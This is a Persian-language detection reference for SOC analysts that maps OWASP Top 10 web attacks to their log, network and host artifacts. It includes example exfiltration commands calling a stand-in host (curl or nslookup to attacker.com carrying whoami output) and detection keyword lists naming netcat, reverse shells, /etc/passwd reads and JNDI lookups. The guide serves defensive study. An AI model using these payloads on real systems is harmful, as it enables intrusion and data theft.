# مرجع جامع و تخصصی حملات وب (بر اساس OWASP Top 10 و Detection Artifacts)

> این مستند برای تحلیلگران امنیت (SOC Tier 1 & Tier 2)، شکارچیان تهدید (Threat Hunters) و آمادگی مصاحبه‌های فنی طراحی شده است. برای هر حمله، **انواع و زیرشاخه‌ها (Attack Variants)** و **آرتیفکت‌های تشخیص در سه لایه (Web/WAF، Network، Host/EDR)** ارائه شده‌اند.

## چارچوب طبقه‌بندی شواهد و Detection Artifacts در لایه وب

| لایه تشخیص (Detection Layer) | منابع لاگ و تله‌متری (Telemetry) | نوع آرتیفکت‌های قابل استخراج | 
| ----- | ----- | ----- | 
| **لایه اپلیکیشن و وب (Web/WAF)** | Apache/Nginx Access & Error Logs، IIS Logs، WAF، Reverse Proxy | URI، پارامترهای Query، بدنه POST، هدرها (`User-Agent`، `Referer`، `Cookie`)، کد وضعیت HTTP، حجم پاسخ (`bytes_out`) و زمان پاسخ (`response_time`) | 
| **لایه شبکه (Network)** | Firewall، Zeek/Suricata (IDS/IPS)، DNS Logs، NetFlow | اتصالات خروجی (Outbound C2/Callback)، ترافیک DNS غیرعادی (Out-of-Band Exfiltration)، پورت‌های غیرمعمول و حجم انتقال داده | 
| **لایه میزبان (Host/EDR)** | Sysmon، Windows Event Logs، Linux Auditd، FIM | ایجاد پروسس‌های فرزند (Child Processes) توسط سرویس وب، تغییر فایل در Web Root، دسترسی به فایل‌های حساس سیستم‌عامل | 

---

# بخش ۱: حملات کلاسیک و تزریق (Injection & Execution Attacks)

## ۱. حمله SQL Injection (SQLi) — مرتبط با OWASP A03

**مفهوم:** زمانی رخ می‌دهد که ورودی کاربر بدون اعتبارسنجی یا پارامتری‌سازی وارد ساختار دستور SQL شده و منطق Query را تغییر دهد.

### انواع (Subtypes) SQL Injection:
1. **In-Band SQLi (کلاسیک):** مهاجم از همان کانال ارتباطی برای تزریق و دریافت نتیجه استفاده می‌کند.
   * **Error-Based SQLi:** استخراج اطلاعات پایگاه داده از طریق پیام‌های خطای ساختاری SQL که در صفحه نمایش داده می‌شوند.
   * **Union-Based SQLi:** استفاده از عملگر `UNION SELECT` برای الحاق نتایج یک جدول دلخواه به خروجی اصلی برنامه.
2. **Inferential / Blind SQLi (کور):** هیچ داده یا خطایی مستقیماً در پاسخ نمایش داده نمی‌شود و مهاجم با تحلیل رفتار سرور اطلاعات را استخراج می‌کند.
   * **Boolean-Based Blind:** ارسال شرط‌های `TRUE` و `FALSE` (مانند `AND 1=1` در برابر `AND 1=2`) و مقایسه تفاوت در محتوا یا حجم پاسخ HTTP.
   * **Time-Based Blind:** استفاده از توابع تأخیر پایگاه داده (`SLEEP()`، `WAITFOR DELAY`، `pg_sleep()`) و اندازه‌گیری زمان پاسخ سرور.
3. **Out-of-Band (OOB) SQLi:** زمانی استفاده می‌شود که پاسخ سرور کند یا محدود است؛ مهاجم پایگاه داده را وادار می‌کند درخواست DNS یا HTTP به سرور خارجی مهاجم بفرستد (مثلاً با `xp_dirtree` در MSSQL یا `UTL_HTTP` در Oracle).

### Detection Artifacts (آرتیفکت‌های تشخیص):
* **لایه Web/WAF:**
  * کاراکترها و کلیدواژه‌های SQL در URI یا Body: `'` (`%27`)، `--`، `#`، `/*`، `UNION SELECT`، `OR 1=1`، `information_schema`، `@@version`، `SLEEP(`، `BENCHMARK(`، `WAITFOR DELAY`.
  * **Error-Based:** افزایش ناگهانی کدهای وضعیت `500 Internal Server Error` همراه با خطاهای دیتابیس در Error Log (مانند `You have an error in your SQL syntax`).
  * **Union-Based:** پاسخ `200 OK` همراه با افزایش غیرعادی در فیلد `bytes_out` نسبت به Baseline آن اندپوینت.
  * **Time-Based:** ثبت مقادیر ثابت و طولانی در فیلد `request_time` / `response_time` (مثلاً دقیقاً `5.00s` یا `10.00s`) متناظر با عدد داخل Payload.
  * **User-Agent:** وجود امضاهای ابزارهای خودکار مانند `sqlmap/1.x` یا `Havij`.
* **لایه Network:**
  * **OOB SQLi:** مشاهده Queryهای DNS با زیردامنه‌های طولانی و Hex-Encoded از سمت سرور پایگاه داده به دامنه‌های خارجی ناشناس.
* **لایه Host/EDR:**
  * در صورت تبدیل شدن SQLi به RCE (مثلاً فعال‌سازی `xp_cmdshell` در MSSQL): ایجاد پروسس‌های `cmd.exe` یا `powershell.exe` به‌عنوان فرزند مستقیم پروسس `sqlservr.exe` (Sysmon Event ID 1).

---

## ۲. حمله Cross-Site Scripting (XSS) — مرتبط با OWASP A03

**مفهوم:** تزریق کدهای اسکریپتی (عمدتاً JavaScript) به صفحات وب قابل‌اعتماد که در مرورگر قربانی اجرا می‌شوند.

### انواع (Subtypes) XSS:
1. **Reflected XSS (غیرماندگار):** Payload مخرب بخشی از درخواست HTTP (معمولاً پارامتر URL) است و بلافاصله در پاسخ همان درخواست بازتاب داده می‌شود. نیازمند فریب کاربر برای کلیک روی لینک آلوده است.
2. **Stored / Persistent XSS (ماندگار):** Payload در پایگاه داده سرور (مثلاً در بخش نظرات، پروفایل کاربری یا تیکت) ذخیره می‌شود و برای هر کاربری که آن صفحه را باز کند اجرا می‌شود.
3. **DOM-Based XSS:** آسیب‌پذیری تماماً در کد جاوااسکریپت سمت کلاینت (Client-Side) رخ می‌دهد؛ جایی که داده‌های ورودی (مانند `location.hash` یا `document.URL`) بدون پاک‌سازی به Sinkهای خطرناک DOM (مثل `innerHTML` یا `eval()`) تزریق می‌شوند، بدون اینکه لزوماً به سرور ارسال شوند.
4. **Blind XSS:** نوعی Stored XSS که در پنل‌های داخلی و مدیریتی (مانند داشبورد ادمین یا سیستم لاگ‌خوانی) اجرا می‌شود و مهاجم با دریافت Callback از مرورگر ادمین متوجه اجرای آن می‌شود.

### Detection Artifacts (آرتیفکت‌های تشخیص):
* **لایه Web/WAF:**
  * تگ‌ها و رویدادهای HTML/JS در پارامترهای GET یا بدنه POST: `<script`، `javascript:`، `onerror=`، `onload=`، `onmouseover=`، `<svg`، `<iframe`، `document.cookie`، `localStorage`، `eval(`، `String.fromCharCode`.
  * نسخه‌های Encoding‌شده برای دور زدن WAF: `%3Cscript%3E`، `&#x3C;script&#x3E;`، `\u003cscript\u003e`.
  * **Reflected XSS:** وجود هدر `Referer` خارجی (مثلاً از وب‌میل یا شبکه‌های اجتماعی) برای درخواستی که حاوی Payload اسکریپتی در URL است.
* **لایه Network:**
  * **Blind / Cookie Exfiltration:** مشاهده درخواست‌های HTTP/DNS از مرورگر کاربران داخلی یا ادمین‌ها به دامنه‌های خارجی مشکوک که حاوی مقادیر Base64‌شده (محتوای Cookie یا DOM) در پارامتر URL هستند.
* **لایه Host/EDR:**
  * این حمله سمت کلاینت اجرا می‌شود و مستقیماً روی سرور وب پروسس نمی‌سازد، اما در لاگ مرورگر یا Proxy سمت کلاینت (در صورت استفاده از BeEF Framework) ارتباطات Polling مداوم با سرور مهاجم دیده می‌شود.

---

## ۳. حمله OS Command Injection — مرتبط با OWASP A03

**مفهوم:** تزریق دستورات سیستم‌عامل از طریق ورودی‌های برنامه وب به دلیل فراخوانی ناامن توابع اجرای دستور (مانند `system()`، `exec()`، `popen()`، `Runtime.getRuntime().exec()`).

### انواع (Subtypes) Command Injection:
1. **Direct / Results-Based Command Injection:** خروجی دستور سیستم‌عامل مستقیماً در پاسخ صفحه وب نمایش داده می‌شود.
2. **Blind Command Injection:** خروجی دستور در صفحه نمایش داده نمی‌شود و مهاجم از روش‌های زیر برای تأیید استفاده می‌کند:
   * **Time-Based:** استفاده از دستوراتی مانند `ping -c 10 127.0.0.1` یا `sleep 10`.
   * **File Redirection:** هدایت خروجی دستور به یک فایل داخل پوشه عمومی وب (`whoami > /var/www/html/out.txt`) و خواندن آن از طریق مرورگر.
   * **Out-of-Band (OOB):** ارسال خروجی دستور از طریق ابزارهای شبکه (`curl http://attacker.com/$(whoami)` یا `nslookup $(whoami).attacker.com`).

### Detection Artifacts (آرتیفکت‌های تشخیص):
* **لایه Web/WAF:**
  * کاراکترهای زنجیره‌سازی دستور (Command Separators) در پارامترها: `;` (`%3B`)، `|` (`%7C`)، `||`، `&` (`%26`)، `&&`، `` ` ``، `$()`، `%0A` (Newline).
  * نام دستورات شناسایی سیستم‌عامل در پارامترها: `whoami`، `id`، `uname`، `cat /etc/passwd`، `net user`، `ipconfig`، `systeminfo`، `wget`، `curl`، `nc` (Netcat)، `bash -i`.
* **لایه Network:**
  * ایجاد اتصال‌های خروجی جدید از سرور وب به اینترنت (Reverse Shell روی پورت‌های غیرمعمول یا درخواست HTTP/DNS برای دانلود ابزارهای ثانویه).
* **لایه Host/EDR (قوی‌ترین شواهد):**
  * **رابطه Parent-Child غیرعادی (Windows Event ID 4688 / Sysmon Event ID 1):** ایجاد پروسس‌های `cmd.exe`، `powershell.exe`، `rundll32.exe` یا `certutil.exe` توسط `w3wp.exe` (IIS)، `httpd.exe` (Apache)، `nginx.exe` یا `java.exe` (Tomcat).
  * **در لینوکس (Auditd / Sysmon for Linux):** اجرای `/bin/sh`، `/bin/bash`، `dash`، `python` یا `perl` با UID کاربر وب‌سرور (`www-data`، `apache`، `nginx`).

---

## ۴. حمله Server-Side Template Injection (SSTI) — مرتبط با OWASP A03

**مفهوم:** تزریق دستورات موتورهای قالب‌ساز سمت سرور (مانند Jinja2 در Python، Twig در PHP، Freemarker در Java) که به مهاجم اجازه می‌دهد منطق قالب را دستکاری کرده و به RCE دست یابد.

### انواع (Subtypes) SSTI:
1. **Plaintext Context:** تزریق مستقیم در متن قالب.
2. **Code Context:** تزریق در داخل یک عبارت برنامه‌نویسی موجود در قالب.

### Detection Artifacts (آرتیفکت‌های تشخیص):
* **لایه Web/WAF:**
  * وجود سینتکس‌های مشخص موتورهای قالب‌ساز در پارامترها: `{{7*7}}`، `${7*7}`، `<%= 7*7 %>`، `#{7*7}`، `*{7*7}`.
  * فراخوانی اشیا و متدهای داخلی زبان برای RCE: `__class__`، `__mro__`، `__subclasses__`، `cycler`، `joiner`، `os.popen`، `freemarker.template.utility.Execute`.
  * مشاهده عدد `49` (نتیجه `7*7`) یا متن خطای موتور قالب‌ساز (مانند `jinja2.exceptions.TemplateSyntaxError`) در پاسخ HTTP.
* **لایه Host/EDR:**
  * مشابه Command Injection، پس از بهره‌برداری موفق، پروسس برنامه وب اقدام به ایجاد Shell سیستم‌عامل می‌کند.

---

# بخش ۲: حملات کنترل دسترسی، نشست و احراز هویت (Access, Session & Auth Attacks)

## ۵. حملات Broken Access Control — مرتبط با OWASP A01

### انواع (Subtypes) اصلی:
1. **IDOR (Insecure Direct Object Reference):** دسترسی مستقیم به اشیا (رکورد دیتابیس، فایل، فاکتور) با تغییر شناسه در URL یا بدنه درخواست بدون بررسی مالکیت کاربر.
2. **Horizontal Privilege Escalation:** دسترسی یک کاربر عادی به داده‌های کاربر عادی دیگری در همان سطح دسترسی.
3. **Vertical Privilege Escalation:** دسترسی کاربر عادی به قابلیت‌ها و اندپوینت‌های مدیر سیستم (Admin).
4. **Forced Browsing:** حدس زدن و درخواست مستقیم مسیرهای مدیریتی یا مخفی بدون عبور از منوهای رابط کاربری (مانند `/admin`، `/backup.zip`).
5. **Directory / Path Traversal:** خروج از مسیر ریشه وب با کاراکترهای نسبی (`../`) برای خواندن فایل‌های سیستم‌عامل.

### Detection Artifacts (آرتیفکت‌های تشخیص):
* **لایه Web/WAF:**
  * **IDOR Scraping:** درخواست‌های سریع و متوالی از یک `Session ID` یا `IP` به الگوی آدرس یکسان با تغییر عدد شناسه (`/api/users/101/profile`، `/api/users/102/profile`، ...) همراه با پاسخ `200 OK`.
  * **Path Traversal:** الگوهای `../`، `..\`، `..%2f`، `%2e%2e/`، `..%252f` (Double Encoding) و Null Byte (`%00`) در پارامترهای فایل، همراه با مسیرهای سیستمی (`etc/passwd`، `windows/win.ini`، `boot.ini`).
  * **Forced Browsing:** تعداد بالای کدهای `403 Forbidden` و `404 Not Found` روی مسیرهای مدیریتی از یک مبدأ، و سپس یک `200 OK`.
* **لایه Host/EDR:**
  * **Path Traversal:** باز شدن فایل‌های حساس سیستم‌عامل (مانند `/etc/shadow` یا فایل‌های پیکربندی خارج از Web Root) توسط پروسس وب‌سرور در لاگ‌های `auditd` یا Sysmon.

---

## ۶. حمله Cross-Site Request Forgery (CSRF) — مرتبط با OWASP A01 / A07

**مفهوم:** وادار کردن مرورگر قربانی احراز هویت‌شده به ارسال یک درخواست ناخواسته تغییر وضعیت (State-Changing Request) به برنامه وب، با تکیه بر ارسال خودکار کوکی‌های نشست توسط مرورگر.

### انواع (Subtypes) CSRF:
1. **GET-Based CSRF:** سوءاستفاده از اندپوینت‌هایی که عملیات حساس را با متد `GET` انجام می‌دهند (مثلاً قرار دادن لینک در تگ `<img>`).
2. **POST-Based CSRF:** استفاده از فرم‌های HTML پنهان که به‌صورت خودکار با جاوااسکریپت (`document.forms[0].submit()`) از سایت مهاجم به سایت قربانی ارسال می‌شوند.
3. **Login CSRF:** وادار کردن قربانی به لاگین کردن در حساب کاربری متعلق به مهاجم برای ردیابی فعالیت‌های بعدی قربانی.

### Detection Artifacts (آرتیفکت‌های تشخیص):
* **لایه Web/WAF:**
  * درخواست‌های تغییر وضعیت (`POST`، `PUT`، `DELETE`) روی اندپوینت‌های حساس (تغییر ایمیل، تغییر رمز، انتقال وجه) که هدر `Referer` یا `Origin` آن‌ها متعلق به یک دامنه خارجی ناشناس است.
  * درخواست‌های حساس فاقد هدرهای سفارشی ضد CSRF (مانند `X-CSRF-Token` یا `X-Requested-With`).

---

## ۷. حملات احراز هویت و مدیریت نشست — مرتبط با OWASP A07

### انواع (Subtypes) اصلی:
1. **Credential Stuffing:** استفاده خودکار از فهرست نام‌های کاربری و رمزهای عبور لورفته از سایر سرویس‌ها برای ورود به برنامه هدف.
2. **Password Spraying:** آزمایش یک رمز عبور رایج روی تعداد زیادی حساب کاربری برای جلوگیری از قفل شدن حساب‌ها (Account Lockout).
3. **Session Hijacking (تصاحب نشست):** سرقت شناسه نشست (`Session ID` یا `JWT`) از طریق XSS، شنود شبکه یا بدافزار و استفاده از آن برای جعل هویت کاربر.
4. **Session Fixation:** فریب قربانی برای ورود به سیستم با یک `Session ID` از پیش تعیین‌شده توسط مهاجم.
5. **JWT Attacks:** دستکاری توکن‌های JWT؛ مانند تغییر الگوریتم امضا به `none` (`"alg": "none"`)، حملات Key Confusion (`RS256` به `HS256`)، یا کرک کردن کلید ضعیف `HMAC`.

### Detection Artifacts (آرتیفکت‌های تشخیص):
* **لایه Web/WAF:**
  * **Brute Force / Stuffing:** نرخ بالای درخواست‌های `POST /login` با کدهای وضعیت `401` یا `200` (با طول پاسخ ثابت خطا) و سپس تغییر ناگهانی به کد `302 Redirect` (ورود موفق).
  * **Session Hijacking:** مشاهده یک `Session ID` یا `Bearer Token` یکسان که هم‌زمان از دو آدرس IP در دو موقعیت جغرافیایی متفاوت (Impossible Travel) یا با دو `User-Agent` کاملاً متضاد ارسال می‌شود.
  * **JWT Manipulation:** خطاهای مکرر `401 Unauthorized` همراه با پیام‌های خطای اعتبارسنجی امضای توکن در لاگ اپلیکیشن.

---

# بخش ۳: حملات فایل، معماری و درخواست‌های سمت سرور (File, Architecture & Server-Side Attacks)

## ۸. حملات File Inclusion و Unrestricted File Upload — مرتبط با OWASP A01 / A05

### انواع (Subtypes) اصلی:
1. **Local File Inclusion (LFI):** وادار کردن برنامه به بارگذاری و اجرای یک فایل محلی موجود روی سرور.
   * **Log Poisoning + LFI:** تزریق کد PHP در هدر `User-Agent` تا در فایل لاگ وب‌سرور ذخیره شود، و سپس فراخوانی فایل لاگ از طریق LFI برای اجرای کد (RCE).
   * **PHP Wrappers:** استفاده از جریان‌هایی مثل `php://filter/convert.base64-encode/resource=index.php` برای خواندن سورس‌کد فایل‌ها بدون اجرای آن‌ها.
2. **Remote File Inclusion (RFI):** وادار کردن برنامه به دانلود و اجرای یک فایل اسکریپتی از یک سرور خارجی تحت کنترل مهاجم.
3. **Unrestricted File Upload (Webshell):** آپلود فایل‌های اجرایی (`.php`، `.jsp`، `.aspx`، `.phtml`) با دور زدن مکانیزم‌های فیلترینگ (تغییر `Content-Type`، پسوندهای دوگانه `shell.php.jpg`، یا دستکاری Magic Bytes).

### Detection Artifacts (آرتیفکت‌های تشخیص):
* **لایه Web/WAF:**
  * **LFI:** وجود رشته‌های `php://filter`، `php://input`، `expect://`، `file://` یا مسیرهای لاگ (`/var/log/apache2/access.log`) در پارامترها.
  * **RFI:** وجود پروتکل‌های خارجی (`http://`، `https://`، `ftp://`، `\\attacker-ip\share`) در پارامترهای بارگذاری فایل/صفحه.
  * **Webshell:** درخواست `POST` به مسیر آپلود، و بلافاصله پس از آن درخواست‌های `GET` یا `POST` به یک فایل جدید در مسیر آپلود (`/uploads/cmd.php?c=whoami`) از همان IP.
* **لایه Network:**
  * **RFI:** مشاهده ترافیک خروجی HTTP/SMB از سرور وب به یک IP خارجی بلافاصله پس از دریافت درخواست کاربر.
* **لایه Host/EDR (آرتیفکت‌های قطعی):**
  * **File Integrity Monitoring (FIM) / Sysmon Event ID 11:** ایجاد فایل‌های با پسوند اسکریپتی/اجرایی (`.php`, `.aspx`, `.jsp`) در دایرکتوری‌های عمومی وب (`wwwroot`, `/var/www/html`).
  * **Sysmon Event ID 1 / 4688:** اجرای دستورات سیستم‌عامل توسط پروسس وب‌سرور.

---

## ۹. حمله Server-Side Request Forgery (SSRF) — مرتبط با OWASP A10

**مفهوم:** وادار کردن سرور برنامه وب به ارسال درخواست‌های HTTP یا سایر پروتکل‌ها به مقاصد داخلی یا خارجی دلخواه مهاجم.

### انواع (Subtypes) SSRF:
1. **Basic (In-Band) SSRF:** پاسخ درخواست ارسال‌شده توسط سرور، مستقیماً به مهاجم بازگردانده می‌شود.
2. **Blind SSRF:** سرور درخواست را ارسال می‌کند اما محتوای پاسخ را به مهاجم نشان نمی‌دهد (مهاجم از تفاوت زمانی یا سرور شنود OOB برای تأیید استفاده می‌کند).
3. **Cloud Metadata SSRF:** هدف قرار دادن سرویس Instance Metadata در زیرساخت‌های ابری (مانند `169.254.169.254` در AWS/Azure/GCP) برای سرقت کلیدهای IAM و توکن‌های امنیتی.
4. **Protocol Smuggling:** استفاده از طرح‌های غیرHTTP مانند `file://`، `gopher://` یا `dict://` برای تعامل مستقیم با سرویس‌های داخلی مثل Redis یا Memcached.

### Detection Artifacts (آرتیفکت‌های تشخیص):
* **لایه Web/WAF:**
  * وجود آدرس‌های لوکال و خصوصی در پارامترهای پذیرنده URL (`?url=`، `?redirect=`، `?webhook=`): `127.0.0.1`، `localhost`، `0.0.0.0`، `[::1]`، `10.x.x.x`، `172.16-31.x.x`، `192.168.x.x`، `169.254.169.254`.
  * تکنیک‌های دور زدن فیلتر IP: تبدیل IP به فرمت Decimal (`http://2130706433/`)، Octal (`http://0177.0.0.1/`)، Hex، یا استفاده از سرویس‌های DNS Rebinding (`127.0.0.1.nip.io`).
* **لایه Network (بسیار مهم):**
  * مشاهده اتصالات خروجی (East-West Traffic) از سرور وب (در ناحیه DMZ) به پورت‌های داخلی شبکه (مانند `8080`، `6379` Redis، `9200` Elasticsearch) یا به آدرس Link-Local `169.254.169.254` در لاگ فایروال یا Zeek.

---

## ۱۰. حمله XML External Entity (XXE) — مرتبط با OWASP A05

**مفهوم:** سوءاستفاده از پردازنده‌های XML پیکربندی‌نشده برای تعریف موجودیت‌های خارجی (External Entities) که امکان خواندن فایل‌های محلی، SSRF یا حملات DoS را فراهم می‌کند.

### انواع (Subtypes) XXE:
1. **In-Band XXE:** محتوای فایل محلی خوانده‌شده مستقیماً در پاسخ XML بازگردانده می‌شود.
2. **Out-of-Band (Blind) XXE:** استفاده از فایل‌های DTD خارجی برای ارسال محتوای فایل‌های سرور به سرور مهاجم از طریق HTTP یا FTP.
3. **Billion Laughs Attack (XML Bomb):** تعریف موجودیت‌های تودرتو برای مصرف کامل حافظه RAM سرور و ایجاد اختلال (DoS).

### Detection Artifacts (آرتیفکت‌های تشخیص):
* **لایه Web/WAF:**
  * وجود کلیدواژه‌های `<!DOCTYPE`، `<!ENTITY`، `SYSTEM`، `PUBLIC` و مسیرهای `file:///` یا `http://` در بدنه درخواست‌های با هدر `Content-Type: application/xml` یا `text/xml` (و حتی آپلود فایل‌های `.svg` یا `.docx`).
* **لایه Network:**
  * اتصال خروجی از سرور وب برای دریافت فایل `.dtd` از یک سرور خارجی ناشناس بلافاصله پس از پردازش یک درخواست XML.
* **لایه Host/EDR:**
  * باز شدن فایل‌های سیستمی (`/etc/passwd` یا `C:\Windows\win.ini`) توسط پروسس مفسر XML سرور.

---

## ۱۱. حمله Insecure Deserialization — مرتبط با OWASP A08

**مفهوم:** دستکاری داده‌های سریال‌سازی‌شده (اشیای تبدیل‌شده به بایت یا رشته برای انتقال/ذخیره) به‌گونه‌ای که هنگام بازسازی (Deserialization) در سرور، زنجیره‌ای از متدهای جادویی (Gadget Chains) فراخوانی شده و منجر به RCE شود.

### انواع (Subtypes):
1. **Binary / Native Deserialization:** در زبان‌هایی مانند Java (`ObjectInputStream`)، .NET (`BinaryFormatter`) و Python (`pickle`).
2. **String-Based Deserialization:** در زبان‌هایی مانند PHP (`unserialize()`) و Ruby (`Marshal.load`).

### Detection Artifacts (آرتیفکت‌های تشخیص):
* **لایه Web/WAF:**
  * مشاهده امضاهای شناخته‌شده داده‌های سریال‌سازی‌شده در کوکی‌ها، پارامترهای فرم یا هدرها:
    * **Java:** شروع رشته با بایت‌های `AC ED 00 05` (در حالت Base64 با `rO0AB` شروع می‌شود).
    * **PHP:** ساختارهای مبتنی بر طول و نوع مانند `O:4:"User":2:{s:4:"name";...}`.
    * **.NET:** رشته‌های Base64 حاوی `AAEAAAD/////` یا کلیدواژه `__VIEWSTATE` دستکاری‌شده.
  * خطاهای `500` در لاگ برنامه با استثناهایی مانند `java.io.InvalidClassException` یا `ClassNotFoundException`.
* **لایه Host/EDR:**
  * اجرای ناگهانی پروسس‌های Shell یا ابزارهای شبکه توسط پروسس‌های Java، PHP-FPM یا IIS Worker.

---

## ۱۲. حملات Request Smuggling و Cache Poisoning — مرتبط با OWASP A04 / A05

### انواع (Subtypes) اصلی:
1. **HTTP Request Smuggling:** سوءاستفاده از اختلاف در نحوه تفسیر طول بدنه درخواست بین سرور جلویی (Front-End / Reverse Proxy / Load Balancer) و سرور عقبی (Back-End) با استفاده هم‌زمان از هدرهای `Content-Length` و `Transfer-Encoding: chunked` (حملات `CL.TE` و `TE.CL`).
2. **Web Cache Poisoning:** دستکاری هدرهای Unkeyed (مانند `X-Forwarded-Host`) برای ذخیره یک پاسخ آلوده به XSS یا Redirect در سرور Cache، تا به تمام کاربران بعدی تحویل داده شود.

### Detection Artifacts (آرتیفکت‌های تشخیص):
* **لایه Web/WAF:**
  * وجود هم‌زمان هر دو هدر `Content-Length` و `Transfer-Encoding` در یک درخواست HTTP (که طبق استاندارد RFC 7230 نامعتبر و نشانه قطعی تلاش برای Smuggling است).
  * وجود مقادیر غیرعادی یا حاوی تگ‌های اسکریپتی در هدرهای غیرمعمول مانند `X-Forwarded-Host`، `X-Original-URL` یا `X-Rewrite-URL`.
  * ثبت کدهای وضعیت `400 Bad Request` در سرور عقبی پس از عبور درخواست از پراکسی جلویی.

---

# بخش ۴: ماتریس جامع همبستگی (Correlation Matrix) برای تیم SOC

این جدول به تحلیلگر کمک می‌کند تا با دیدن هر نشانه در لاگ وب، بلافاصله آرتیفکت تکمیلی را در سایر لایه‌ها جستجو کند:

| نوع حمله | آرتیفکت اولیه در لاگ Web/WAF | آرتیفکت تأییدکننده در Network / Firewall | آرتیفکت قطعی در Host / EDR / Sysmon | 
| ----- | ----- | ----- | ----- | 
| **SQL Injection** | `UNION SELECT`، `SLEEP(5)`، کد `500` یا تغییر شدید `bytes_out` | Queryهای DNS با زیردامنه‌های طولانی از سرور DB (در OOB SQLi) | `sqlservr.exe` ← `cmd.exe` یا `powershell.exe` (در صورت فعال بودن `xp_cmdshell`) | 
| **Command Injection** | جداکننده‌های `;`، `|`، `$()` و دستورات `whoami` / `id` | اتصال خروجی Reverse Shell از سرور وب به IP خارجی | `w3wp.exe` / `apache2` / `nginx` ← `cmd.exe` / `/bin/sh` (Sysmon 1 / Event 4688) | 
| **Webshell Upload** | `POST /upload` و بلافاصله `GET /uploads/file.php` | ترافیک C2 یا دانلود ابزارهای پس از نفوذ از سرور وب | ایجاد فایل اسکریپتی در پوشه وب (Sysmon 11) + اجرای Shell توسط وب‌سرور | 
| **SSRF** | پارامتر `?url=` با مقادیر `127.0.0.1` یا `169.254.169.254` | ترافیک خروجی از سرور وب (DMZ) به IPهای داخلی یا سرویس Metadata | تغییر در لاگ‌های سرویس‌های داخلی مقصد (مانند لاگ Redis یا پنل داخلی) | 
| **Log4Shell / Deserialization** | `${jndi:ldap://...}` یا رشته Base64 با شروع `rO0AB` | اتصال خروجی از سرور وب به پورت‌های `389` (LDAP) یا `1099` (RMI) | بارگذاری کلاس مخرب در حافظه Java و اجرای پروسس فرزند Shell | 
| **Path Traversal / LFI** | توالی `../../` یا `php://filter` همراه با کد `200 OK` | بدون ترافیک شبکه اضافه (مگر در حالت RFI) | دسترسی پروسس وب‌سرور به فایل‌های خارج از Web Root (`/etc/passwd`) در `auditd` | 
